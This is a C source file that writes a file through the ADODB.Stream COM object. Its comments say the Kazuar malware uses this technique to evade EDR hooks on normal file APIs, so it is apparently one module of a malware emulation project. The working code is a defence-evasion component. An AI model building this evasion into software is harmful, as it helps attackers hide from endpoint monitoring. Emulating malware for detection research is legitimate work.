// adodb_stream.c — Write file via ADODB.Stream COM object
// Kazuar uses ADODB.Stream instead of CreateFile/WriteFile
// to avoid EDR hooks on file I/O APIs
// Technique: CoCreateInstance(ADODB.Stream) -> Open -> Write -> SaveToFile
#include "global.h"

#ifdef ENABLE_ADODB_WRITE

BOOL WriteFileViaADODB(LPCWSTR wszFilePath, const BYTE* pData, DWORD cbData) {
    HRESULT hr;
    IDispatch* pStream = NULL;

    // CLSID for ADODB.Stream: {00000566-0000-0010-8000-00AA006D2EA4}
    CLSID clsidStream;
    CLSIDFromString(L"{00000566-0000-0010-8000-00AA006D2EA4}", &clsidStream);

    DebugLog("[ADODB] Creating ADODB.Stream instance");
    hr = CoCreateInstance(&clsidStream, NULL, CLSCTX_INPROC_SERVER,
                          &IID_IDispatch, (LPVOID*)&pStream);
    if (FAILED(hr)) { DebugLog("[-] ADODB.Stream CoCreateInstance failed"); return FALSE; }

    DISPID dispid;
    DISPPARAMS params;
    VARIANT vResult;

    // Set Type = 1 (adTypeBinary)
    {
        OLECHAR* name = L"Type";
        pStream->lpVtbl->GetIDsOfNames(pStream, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);
        VARIANT vType; vType.vt = VT_I4; vType.lVal = 1;
        DISPID putId = DISPID_PROPERTYPUT;
        params = (DISPPARAMS){ &vType, &putId, 1, 1 };
        pStream->lpVtbl->Invoke(pStream, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                DISPATCH_PROPERTYPUT, &params, NULL, NULL, NULL);
    }

    // Set Mode = 3 (adModeReadWrite)
    {
        OLECHAR* name = L"Mode";
        pStream->lpVtbl->GetIDsOfNames(pStream, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);
        VARIANT vMode; vMode.vt = VT_I4; vMode.lVal = 3;
        DISPID putId = DISPID_PROPERTYPUT;
        params = (DISPPARAMS){ &vMode, &putId, 1, 1 };
        pStream->lpVtbl->Invoke(pStream, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                DISPATCH_PROPERTYPUT, &params, NULL, NULL, NULL);
    }

    // Open
    {
        OLECHAR* name = L"Open";
        pStream->lpVtbl->GetIDsOfNames(pStream, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);
        params = (DISPPARAMS){ NULL, NULL, 0, 0 };
        hr = pStream->lpVtbl->Invoke(pStream, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                     DISPATCH_METHOD, &params, NULL, NULL, NULL);
        if (FAILED(hr)) { DebugLog("[-] ADODB Open failed"); goto cleanup; }
    }

    // Write (binary data via SAFEARRAY)
    {
        OLECHAR* name = L"Write";
        pStream->lpVtbl->GetIDsOfNames(pStream, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);

        SAFEARRAYBOUND bound = { cbData, 0 };
        SAFEARRAY* psa = SafeArrayCreate(VT_UI1, 1, &bound);
        BYTE* pArrayData = NULL;
        SafeArrayAccessData(psa, (void**)&pArrayData);
        memcpy(pArrayData, pData, cbData);
        SafeArrayUnaccessData(psa);

        VARIANT vData;
        vData.vt = VT_ARRAY | VT_UI1;
        vData.parray = psa;

        params = (DISPPARAMS){ &vData, NULL, 1, 0 };
        hr = pStream->lpVtbl->Invoke(pStream, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                     DISPATCH_METHOD, &params, NULL, NULL, NULL);
        SafeArrayDestroy(psa);
        if (FAILED(hr)) { DebugLog("[-] ADODB Write failed"); goto cleanup; }
    }

    // SaveToFile(path, adSaveCreateOverWrite=2)
    {
        OLECHAR* name = L"SaveToFile";
        pStream->lpVtbl->GetIDsOfNames(pStream, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);

        VARIANT args[2];
        args[1].vt = VT_BSTR; args[1].bstrVal = SysAllocString(wszFilePath);
        args[0].vt = VT_I4;   args[0].lVal = 2; // adSaveCreateOverWrite

        params = (DISPPARAMS){ args, NULL, 2, 0 };
        hr = pStream->lpVtbl->Invoke(pStream, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                     DISPATCH_METHOD, &params, NULL, NULL, NULL);
        SysFreeString(args[1].bstrVal);
        if (FAILED(hr)) { DebugLog("[-] ADODB SaveToFile failed"); goto cleanup; }
    }

    // Close
    {
        OLECHAR* name = L"Close";
        pStream->lpVtbl->GetIDsOfNames(pStream, &IID_NULL, &name, 1, LOCALE_USER_DEFAULT, &dispid);
        params = (DISPPARAMS){ NULL, NULL, 0, 0 };
        pStream->lpVtbl->Invoke(pStream, dispid, &IID_NULL, LOCALE_USER_DEFAULT,
                                DISPATCH_METHOD, &params, NULL, NULL, NULL);
    }

    DebugLog("[ADODB] File written successfully via ADODB.Stream");

cleanup:
    if (pStream) pStream->lpVtbl->Release(pStream);
    return SUCCEEDED(hr);
}

#endif // ENABLE_ADODB_WRITE
